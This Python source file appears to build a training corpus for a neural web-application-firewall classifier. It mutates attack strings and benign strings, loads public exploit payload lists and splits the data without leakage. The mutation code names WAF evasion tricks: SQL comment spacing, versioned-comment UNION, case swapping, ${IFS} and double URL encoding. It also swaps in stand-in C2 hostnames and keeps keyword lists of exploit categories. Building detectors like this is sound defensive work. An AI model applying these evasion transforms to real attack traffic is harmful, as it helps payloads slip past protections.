        s = s.replace("evil.example", f"c2-{rng.randint(1,99)}.example.net")

    r = rng.random()
    if r < 0.25 and " " in s and ("SELECT" in s.upper() or "UNION" in s.upper()):
        s = s.replace(" ", "/**/")
    elif r < 0.42 and "UNION" in s.upper():
        s = s.replace("UNION", "/*!50000UnIoN*/").replace("SELECT", "/*!50000SeLeCt*/")
    elif r < 0.58:
        chars = []
        for ch in s:
            if ch.isalpha() and rng.random() < 0.35:
                chars.append(ch.swapcase())
            else:
                chars.append(ch)
        s = "".join(chars)

    if rng.random() < 0.10:
        s = s.replace("'", "\\u0027").replace("<", "\\u003c").replace("_", "\\u005f")
    elif rng.random() < 0.10 and " " in s:
        s = s.replace(" ", rng.choice(["\t", "${IFS}", "\n"]))

    if rng.random() < 0.22:
        s = urllib.parse.quote(s, safe="/?=&:")
    elif rng.random() < 0.12:
        s = urllib.parse.quote(urllib.parse.quote(s, safe=""), safe="")

    if rng.random() < 0.12 and len(s) < 300:
        pad = rng.choice(["comment=Hello world ", "note=Status update: ", "{\"text\": \"", "description=User profile: "])
        s = f"{pad}{s}"
    elif rng.random() < 0.25 and not s.startswith("/") and not s.startswith("{"):
        param = rng.choice(["q", "id", "search", "expr", "input", "redirect", "file", "filter", "name"])
        s = f"{param}={s}"
    return s


def _mutate_benign(text: str, rng: random.Random, cat: str) -> str:
    s = text
    if cat in {"natural_prose", "dev_docs_sql_xss"}:
        if "O'Connor" in s and rng.random() < 0.7:
            s = s.replace("O'Connor", rng.choice(_PROSE_NAMES))
        if "München" in s and rng.random() < 0.7:
            s = s.replace("München", rng.choice(_PROSE_CITIES))
        if rng.random() < 0.5:
            tag = rng.choice(["v2", "v3", "draft", "final", "2026-Q4", "ch-prod"])
            s = f"{s} ({tag} #{rng.randint(1, 9999)})"
    elif cat == "api_json_graphql":
        s = s.replace("42", str(rng.randint(1, 9999))).replace("2026", str(rng.randint(2020, 2027)))
        if rng.random() < 0.4:
            s = s.replace("active", rng.choice(["pending", "archived", "verified", "open"]))
    elif cat == "enterprise_jsf_richfaces":
        s = s.replace("42", str(rng.randint(10, 9999)))
        for p in ("dashboard", "records", "consentForm"):
            if p in s:
                s = s.replace(p, rng.choice(_JSF_PAGES))
    elif cat == "tokens_headers_ids":
        if "1042" in s:
            s = s.replace("1042", str(rng.randint(100, 99999)))
        if "550e8400" in s:
            s = f"{rng.randrange(16**8):08x}-{rng.randrange(16**4):04x}-4{rng.randrange(16**3):03x}-8{rng.randrange(16**3):03x}-{rng.randrange(16**12):012x}"
    elif cat == "dev_docs_sql_xss" and rng.random() < 0.5:
        tbl = rng.choice(_SQL_TABLES)
        cols = rng.choice(["id, name", "id, email", "count(*)", "id, status, created_at"])
        val = rng.choice(["active", "shipped", "ok", "pending"])
        s = f"```sql\nSELECT {cols} FROM {tbl} WHERE status = '{val}' LIMIT {rng.randint(5, 100)};\n```"
    elif cat == "http_headers_short_params" and rng.random() < 0.5:
        k = rng.choice(["page", "sort", "tab", "mode", "locale", "filter", "view", "limit", "offset", "q"])
        v = rng.choice(["active", "true", "false", "10", "25", "desc", "en-US", "de-DE", "overview", "keep-alive"])
        s = f"{k}={v}" if rng.random() < 0.5 else f"{k}={v}&id={rng.randint(1, 9999)}"
    elif cat == "ecommerce_graphql_quotes" and rng.random() < 0.65:
        name = rng.choice(_PROSE_NAMES)
        sz = rng.choice(['12"', '24"', '3/4"', '100%', '50%'])
        item = rng.choice(["cotton shirt", "winter boots", "leather belt", "monitor stand", "hiking jacket"])
        r2 = rng.random()
        if r2 < 0.35:
            s = f"{name}'s {sz} {item}"
        elif r2 < 0.65:
            ent = rng.choice(["product", "order", "user", "invoice", "study"])
            s = f"query{{{ent}(id:{rng.randint(1,999)}){{id name status}}}}"
        else:
            s = s.replace("O'Brien", name).replace('12"', sz).replace("100%", sz)
    elif cat == "benign_files_xml_html" and rng.random() < 0.65:
        r2 = rng.random()
        if r2 < 0.40:
            w = rng.choice(["document", "report", "invoice", "manual", "summary", "export", "photo", "config"])
            ext = rng.choice(["pdf", "docx", "csv", "png", "txt", "xml", "json", "xlsx"])
            s = f"{w}_{rng.randint(1, 9999)}.{ext}" if rng.random() < 0.7 else f"{w}.{ext}"
        elif r2 < 0.70:
            tag = rng.choice(["order", "note", "item", "report", "profile"])
            name = rng.choice(_PROSE_NAMES)
            s = f'<?xml version="1.0"?><{tag}><id>{rng.randint(1,999)}</id><name>{name}</name></{tag}>'
        else:
            ht = rng.choice(["b", "i", "p", "span"])
            s = f"<{ht}>{rng.choice(['Great product', 'Fast shipping', 'Order confirmed'])} #{rng.randint(1,999)}</{ht}>"
    elif cat == "benign_code_identifiers" and rng.random() < 0.5:
        fn = rng.choice(["ecosystem", "executor", "calculateTotal", "processOrder", "validateInput", "getSummary"])
        s = f"{rng.choice(['foo', 'bar', 'fn', 'op'])}={fn}({rng.choice(['', '42', '100', 'true'])})"
    elif cat == "web_paths_and_forms" and rng.random() < 0.4:
        s = s.replace("20", str(rng.randint(5, 100))).replace("xyz123", f"tok_{rng.randint(1000, 99999)}")
    elif cat == "oauth_and_opaque_tokens":
        b64u = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
        r2 = rng.random()
        if r2 < 0.55:
            # Synthetic OAuth2 / Entra / OIDC authorization code with realistic -- and _ runs
            p1 = "".join(rng.choice(b64u) for _ in range(rng.randint(36, 96)))
            p2 = "".join(rng.choice(b64u) for _ in range(rng.randint(48, 128)))
            if rng.random() < 0.6:
                ins = rng.randint(4, max(5, len(p2) - 4))
                p2 = p2[:ins] + "--" + p2[ins + 2 :]
            tok = f"0.{p1}.{p2}" if rng.random() < 0.7 else f"4/{p1}_{p2}"
            s = f"{rng.choice(['code', 'state', 'id_token', 'session_state'])}={tok}" if rng.random() < 0.5 else tok
        elif r2 < 0.80:
            # Benign image data URI (png/jpeg/webp)
            b64s = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/="
            mime = rng.choice(["image/png", "image/jpeg", "image/webp"])
            body = "".join(rng.choice(b64s) for _ in range(rng.randint(48, 140)))
            s = f"data:{mime};base64,{body}"
        else:
            # Signed ViewState / CSRF token
            s = f"{rng.randint(-999999999999, -100000)}:{rng.randint(-999999999999, -100000)}"
    elif cat == "benign_urls_markdown":
        dom = rng.choice(["example.com", "docs.python.org", "developer.mozilla.org", "app.example.org", "portal.example.net"])
        path = rng.choice(["docs/guide", "v1/items", "dashboard?tab=overview", f"posts/{rng.randint(1,999)}", "auth/callback?state=ok"])
        r2 = rng.random()
        if r2 < 0.45:
            p = rng.choice(["x", "url", "redirect", "callback", "referer", "next"])
            s = f"{p}=https://{dom}/{path}"
        elif r2 < 0.80:
            lbl = rng.choice(["link", "documentation", "read more", "guide", "reference"])
            s = f"[{lbl}](https://{dom}/{path})"
        else:
            s = f"https://{dom}/{path}"
    elif cat == "benign_multipart_and_headers":
        if "Report" in s or "summary" in s:
            s = f"{s} (Q{rng.randint(1,4)} #{rng.randint(10,999)})"
        elif s.endswith((".pdf", ".png")):
            s = f"{rng.choice(['report', 'invoice', 'summary', 'avatar', 'chart'])}_{rng.randint(1,9999)}.{s.rsplit('.', 1)[1]}"
    elif cat == "benign_json_objects":
        s = s.replace("42", str(rng.randint(1, 9999))).replace("25", str(rng.randint(5, 100)))
    elif cat in {"util_client_agents", "util_header_values", "util_quoted_text"}:
        s = quote_variants(s, rng)
    return _wrap_benign_context(s, rng)


def _wrap_benign_context(s: str, rng: random.Random) -> str:
    """Give harmless values the same encodings and parameter wrappers attacks get.

    Attacks are URL-encoded and put behind 'q=' in _mutate_attack; if benign values never are,
    the model learns '%3B' or 'q=' as an attack sign.
    """
    if rng.random() < 0.18:
        s = urllib.parse.quote(s, safe="/?=&:")
    elif rng.random() < 0.03:
        s = urllib.parse.quote(urllib.parse.quote(s, safe=""), safe="")
    if rng.random() < 0.06 and len(s) < 300:
        pad = rng.choice(["comment=Hello world ", "note=Status update: ", "{\"text\": \"", "description=User profile: "])
        s = f"{pad}{s}"
    elif rng.random() < 0.25 and not s.startswith("/") and not s.startswith("{"):
        param = rng.choice(["q", "id", "search", "expr", "input", "redirect", "file", "filter", "name", "value", "pref"])
        s = f"{param}={s}"
    return s


Template = Union[str, Callable[[random.Random], str]]


def _partition_templates(
    templates_by_cat: dict[str, list[Template]],
    rng: random.Random,
) -> tuple[dict[str, list[Template]], dict[str, list[Template]], dict[str, list[Template]]]:
    """Partition base templates (strings or patterns) into disjoint train / val / test buckets."""
    tr: dict[str, list[Template]] = {}
    va: dict[str, list[Template]] = {}
    te: dict[str, list[Template]] = {}
    for cat, items in templates_by_cat.items():
        shuffled = list(items)
        rng.shuffle(shuffled)
        n = len(shuffled)
        if n < 3:
            tr[cat], va[cat], te[cat] = shuffled, shuffled, shuffled
            continue
        n_te = max(1, round(n * 0.20))
        n_va = max(1, round(n * 0.15))
        if n_te + n_va >= n:
            n_te, n_va = 1, 1
        te[cat] = shuffled[:n_te]
        va[cat] = shuffled[n_te : n_te + n_va]
        tr[cat] = shuffled[n_te + n_va :]
    return tr, va, te


def _sample_from_buckets(
    atk_buckets: dict[str, list[Template]],
    ben_buckets: dict[str, list[Template]],
    total_n: int,
    rng: random.Random,
) -> list[PayloadSample]:
    samples: list[PayloadSample] = []
    atk_cats = list(atk_buckets.keys())
    ben_cats = list(ben_buckets.keys())
    half = total_n // 2
    for i in range(half):
        cat = atk_cats[i % len(atk_cats)]
        base = rng.choice(atk_buckets[cat])
        if callable(base):
            base = base(rng)
        samples.append(PayloadSample(text=_mutate_attack(base, rng), label=1, category=cat))
    for i in range(total_n - half):
        cat = ben_cats[i % len(ben_cats)]
        base = rng.choice(ben_buckets[cat])
        if callable(base):
            base = base(rng)
        samples.append(PayloadSample(text=_mutate_benign(base, rng, cat), label=0, category=cat))
    rng.shuffle(samples)
    return samples


def load_external_lines(paths: list[str | Path], label: int, category: str = "external", max_lines: int = 20000) -> list[PayloadSample]:
    """Optional helper for Colab to merge public PayloadsAllTheThings / CRS regression lines."""
    out: list[PayloadSample] = []
    for p in paths:
        path = Path(p)
        if not path.exists():
            continue
        for line in path.read_text(encoding="utf-8", errors="ignore").splitlines():
            s = line.strip()
            if s and not s.startswith("#") and len(s) <= 2048:
                out.append(PayloadSample(text=s, label=label, category=category))
                if len(out) >= max_lines:
                    return out
    return out


_EXPLOIT_DIR_ALLOW = (
    "sql", "xss", "command", "template", "ssti", "traversal", "lfi", "xxe",
    "nosql", "ldap", "ssrf", "prototype", "deserialization", "crlf", "php",
    "java", "injection", "inclusion", "fuzzing", "payload",
)
_EXPLOIT_DIR_DENY = (
    "directory", "wordlists", "usernames", "passwords", "subdomains", "headers", "extensions", "discovery",
    # Real browser User-Agents are harmless (payload_v5 learnt 2.5 million of them as attacks);
    # load_public_benign_lists uses them as benign samples instead.
    "user-agents",
)
def load_external_split(
    paths: list[str | Path],
    seed: int = 42,
    max_lines: int = 80000,
) -> tuple[list[PayloadSample], list[PayloadSample], list[PayloadSample]]:
    """Load public exploit payload files (filtering out plain-word fuzz lists) and split 70/15/15.

    When ``MTAWAF_OFFLINE_CORAZA_TEACHER=1`` and ``libcoraza_crs.so`` is available locally,
    lines rejected by ``has_exploit_grammar`` that contain punctuation/operators are evaluated
    offline by Coraza PL1 (rules 921000..949999) so the neural model distills long-tail public
    attacks with zero runtime Coraza dependency.
    """
    import concurrent.futures
    import os
    import time

    seen: set[str] = set()
    files: list[Path] = []
    for raw in paths:
        p = Path(raw)
        if not p.exists():
            continue
        if p.is_dir():
            for fp in sorted(p.rglob("*.txt")):
                low = str(fp).lower()
                if any(d in low for d in _EXPLOIT_DIR_DENY):
                    continue
                if any(a in low for a in _EXPLOIT_DIR_ALLOW) and (
                    "intruder" in low or "payload" in low or "fuzzing" in low or "payloadbox" in low
                ):
                    files.append(fp)
        else:
            files.append(p)

    use_teacher = os.environ.get("MTAWAF_OFFLINE_CORAZA_TEACHER") == "1"
    max_teacher_candidates = int(os.environ.get("MTAWAF_TEACHER_MAX_CANDIDATES", "35000"))
    teacher_cands: list[str] = []
    teacher_seen: set[str] = set()

    items: list[PayloadSample] = []
    for fp in files:
        for line in fp.read_text(encoding="utf-8", errors="ignore").splitlines():
            s = line.strip()
            if not s or s.startswith("#") or len(s) < 4 or len(s) > 2048:
                continue
            if has_exploit_grammar(s):
                if s not in seen and len(items) < max_lines:
                    seen.add(s)
                    items.append(PayloadSample(text=s, label=1, category="external_public"))
            elif use_teacher and len(teacher_cands) < max_teacher_candidates and s not in teacher_seen:
                if any(not c.isalnum() and not c.isspace() for c in s):
                    teacher_seen.add(s)
                    teacher_cands.append(s)
        if len(items) >= max_lines and (not use_teacher or len(teacher_cands) >= max_teacher_candidates):
            break

    if use_teacher and teacher_cands and len(items) < max_lines:
        t0 = time.monotonic()
        try:
            from mtawaf.engines.embedded_coraza import EmbeddedCorazaEngine
            from mtawaf.schema import RequestEvent

            eng = EmbeddedCorazaEngine(
                {
                    "enabled": True,
                    "max_paranoia": 1,
                    "static_blocklist": False,
                    "block_cms_probes": False,
                }
            )
            if not eng.enabled:
                raise RuntimeError("EmbeddedCorazaEngine failed to load libcoraza_crs.so")

            def _probe(s: str) -> str | None:
                ev = RequestEvent(
                    ts=1700000000.0,
                    client_ip="198.51.100.1",
                    method="GET",
                    host="teacher.example",
                    path="/search",
                    query="q=" + urllib.parse.quote(s, safe=""),
                    user_agent=s if ("(" in s or "${" in s) else "Mozilla/5.0",
                )
                sig, _status, _reasons = eng.evaluate(ev)
                if getattr(sig, "pl1_score", sig.total_score) >= 5 and any(
                    921000 <= int(rid) < 950000 for rid, _ in sig.matched_rules
                ):
                    return s
                return None

            admitted = 0
            budget = max_lines - len(items)
            with concurrent.futures.ThreadPoolExecutor(max_workers=12) as pool:
                for hit in pool.map(_probe, teacher_cands, chunksize=64):
                    if hit is not None and hit not in seen:
                        seen.add(hit)
                        items.append(PayloadSample(text=hit, label=1, category="coraza_teacher_public"))
                        admitted += 1
                        if admitted >= budget:
                            break
            dt = time.monotonic() - t0
            print(
                f"[CORAZA-TEACHER] scanned={len(teacher_cands)} admitted={admitted} "
                f"total_ext={len(items)} elapsed={dt:.1f}s",
                flush=True,
            )
        except Exception as exc:
            print(f"[CORAZA-TEACHER] skipped ({exc})", flush=True)

    return _split_by_family_key(items, seed)


def _near_duplicate_key(text: str) -> str:
    """Lines that differ only in case, digits, spacing or host names share a key."""
    k = urllib.parse.unquote_plus(text).lower()
    k = re.sub(r"\d+", "0", k)
    k = re.sub(r"[a-z0-9-]+\.(?:com|net|org|example|io|ch)\b", "H", k)
    return re.sub(r"\s+", "", k)[:96]


def _split_by_family_key(items: list[PayloadSample], seed: int) -> tuple[list[PayloadSample], list[PayloadSample], list[PayloadSample]]:
    """Split 70/15/15 so that near-duplicates land in the same split, not across splits."""
    tr: list[PayloadSample] = []
    va: list[PayloadSample] = []
    te: list[PayloadSample] = []
    for it in items:
        h = int(hashlib.sha256(f"{seed}:{_near_duplicate_key(it.text)}".encode()).hexdigest()[:8], 16) % 100
        (tr if h < 70 else va if h < 85 else te).append(it)
    rng = random.Random(seed)
    for part in (tr, va, te):
        rng.shuffle(part)
    return tr, va, te


def load_public_benign_lists(
    seclists_fuzzing_dir: str | Path,
    seed: int = 42,
    max_lines: int = 20000,
) -> tuple[list[PayloadSample], list[PayloadSample], list[PayloadSample]]:
    """Real browser and app User-Agents from SecLists as benign samples (quoted at times)."""
    root = Path(seclists_fuzzing_dir) / "User-Agents"
    if not root.exists():
        return [], [], []
    rng = random.Random(seed)
    files = sorted(root.rglob("*.txt"))
    rng.shuffle(files)
    seen: set[str] = set()
    items: list[PayloadSample] = []
    per_file = max(20, max_lines // max(1, len(files)) * 4)
    for fp in files:
        lines = [ln.strip() for ln in fp.read_text(encoding="utf-8", errors="ignore").splitlines()]
        rng.shuffle(lines)
        taken = 0
        for ln in lines:
            if taken >= per_file:
                break
            if ln in seen or not 8 <= len(ln) <= 512 or has_exploit_grammar(ln):
                continue
            seen.add(ln)
            taken += 1
            items.append(PayloadSample(text=quote_variants(ln, rng), label=0, category="public_user_agents"))
        if len(items) >= max_lines:
            break
    return _split_by_family_key(items[:max_lines], seed)


def load_csic_2010_split(
    csic_dir: str | Path,
    seed: int = 42,
    max_benign: int = 15000,
    max_attack: int = 12000,
) -> tuple[list[PayloadSample], list[PayloadSample], list[PayloadSample]]:
    """Load CSIC 2010 public HTTP dataset (CSV or raw traffic files) and split 70/15/15."""
    root = Path(csic_dir)
    if not root.exists():
        return [], [], []

    benign: list[PayloadSample] = []
    attack: list[PayloadSample] = []
    seen: set[tuple[int, str]] = set()

    for csv_path in sorted(root.rglob("*.csv")):
        try:
            with csv_path.open("r", encoding="utf-8", errors="ignore") as fh:
                reader = csv.DictReader(fh)
                for row in reader:
                    lbl_raw = str(row.get("classification") or row.get("Label") or row.get("label") or "").strip().lower()
                    if lbl_raw in {"normal", "0", "benign"}:
                        lbl = 0
                    elif lbl_raw in {"anomalous", "1", "attack"}:
                        lbl = 1
                    else:
                        continue
                    url_s = str(row.get("URL") or row.get("url") or "")
                    content_s = str(row.get("content") or row.get("Content") or "")
                    q = url_s.split("?", 1)[1] if "?" in url_s else ""
                    cand = urllib.parse.unquote_plus(content_s or q or url_s).strip()
                    if len(cand) < 4 or (lbl, cand[:512]) in seen:
                        continue
                    seen.add((lbl, cand[:512]))
                    if lbl == 0 and len(benign) < max_benign:
                        benign.append(PayloadSample(text=cand[:1024], label=0, category="csic_benign"))
                    elif lbl == 1 and len(attack) < max_attack and has_exploit_grammar(cand):
                        attack.append(PayloadSample(text=cand[:1024], label=1, category="csic_attack"))
        except Exception:
            continue

    for txt_path in sorted(root.rglob("*.txt")):
        low = txt_path.name.lower()
        if "normal" in low:
            lbl = 0
        elif "anomalous" in low or "attack" in low:
            lbl = 1
        else:
            continue
        try:
            raw_text = txt_path.read_text(encoding="utf-8", errors="ignore")
            for block in raw_text.split("\n\n"):
                lines = [ln.strip() for ln in block.splitlines() if ln.strip()]
                if not lines:
                    continue
                first = lines[0]
                if not (first.startswith("GET ") or first.startswith("POST ") or first.startswith("PUT ")):
                    continue
                parts = first.split(" ", 2)
                url_s = parts[1] if len(parts) >= 2 else ""
                q = url_s.split("?", 1)[1] if "?" in url_s else ""
                body_cand = ""
                if first.startswith(("POST ", "PUT ")) and len(lines) >= 2 and ":" not in lines[-1]:
                    body_cand = lines[-1]
                cand = urllib.parse.unquote_plus(body_cand or q).strip()
                if len(cand) < 4 or (lbl, cand[:512]) in seen:
                    continue
                if lbl == 1 and not has_exploit_grammar(cand):
                    continue
                seen.add((lbl, cand[:512]))
                if lbl == 0 and len(benign) < max_benign:
                    benign.append(PayloadSample(text=cand[:1024], label=0, category="csic_benign"))
                elif lbl == 1 and len(attack) < max_attack:
                    attack.append(PayloadSample(text=cand[:1024], label=1, category="csic_attack"))
        except Exception:
            continue

    all_items = benign + attack
    if not all_items:
        return [], [], []
    rng = random.Random(seed)
    rng.shuffle(all_items)
    n = len(all_items)
    n_tr = int(n * 0.70)
    n_va = int(n * 0.15)
    return all_items[:n_tr], all_items[n_tr : n_tr + n_va], all_items[n_tr + n_va :]


def load_real_benign_text_split(
    paths: list[str | Path],
    seed: int = 42,
    max_lines: int = 20000,
) -> tuple[list[PayloadSample], list[PayloadSample], list[PayloadSample]]:
    """Load newline-delimited real public benign text strings and split 70/15/15."""
    seen: set[str] = set()
    items: list[PayloadSample] = []
    for raw in paths:
        p = Path(raw)
        if not p.exists():
            continue
        for line in p.read_text(encoding="utf-8", errors="ignore").splitlines():
            s = line.strip()
            if len(s) < 4 or len(s) > 400 or s in seen:
                continue
            seen.add(s)
            items.append(PayloadSample(text=s, label=0, category="real_public_benign"))
            if len(items) >= max_lines:
                break
        if len(items) >= max_lines:
            break
    if not items:
        return [], [], []
    rng = random.Random(seed)
    rng.shuffle(items)
    n = len(items)
    n_tr = int(n * 0.70)
    n_va = int(n * 0.15)
    return items[:n_tr], items[n_tr : n_tr + n_va], items[n_tr + n_va :]


def build_split_corpus(
    n_train: int = 40000,
    n_val: int = 6000,
    n_test: int = 8000,
    seed: int = 42,
    final: bool = False,
) -> tuple[list[PayloadSample], list[PayloadSample], list[PayloadSample]]:
    """Build (train, val, test) splits with zero base-template leakage between splits.

    final=True trains on the test patterns too (attack and benign); the test split then only
    checks the export, and the measuring run with the same seed gives the honest numbers.
    """
    rng = random.Random(seed)
    atk_tr, atk_va, atk_te = _partition_templates({**ATTACK_TEMPLATES, **ATTACK_GENERATORS}, rng)
    ben_tr, ben_va, ben_te = _partition_templates({**BENIGN_TEMPLATES, **UTILITY_BENIGN_PATTERNS}, rng)
    if final:
        atk_tr = {c: atk_tr[c] + [t for t in atk_te[c] if t not in atk_tr[c]] for c in atk_tr}
        ben_tr = {c: ben_tr[c] + [t for t in ben_te[c] if t not in ben_tr[c]] for c in ben_tr}
    return (
        _sample_from_buckets(atk_tr, ben_tr, n_train, rng),
        _sample_from_buckets(atk_va, ben_va, n_val, rng),
        _sample_from_buckets(atk_te, ben_te, n_test, rng),
    )
